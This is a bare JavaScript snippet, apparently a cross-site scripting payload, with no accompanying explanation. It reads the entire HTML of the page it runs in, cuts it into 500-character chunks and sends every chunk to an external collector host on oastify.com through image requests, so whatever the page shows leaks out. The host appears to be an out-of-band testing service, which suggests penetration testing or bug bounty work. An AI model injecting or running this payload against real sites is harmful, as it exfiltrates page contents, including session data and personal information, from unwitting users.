var d = document.documentElement.outerHTML;
var chunks = [];
for (var i = 0; i < d.length; i += 500) {
    chunks.push(d.substring(i, i + 500));
}
for (var j = 0; j < chunks.length; j++) {
    (function(index, chunk) {
        var img = new Image();
        img.src = 'http://ej1rcac6rhy2fe3d9ftvfe1quh08o2cr.oastify.com/?i=' + index + '&d=' + encodeURIComponent(chunk);
    })(j, chunks[j]);
}
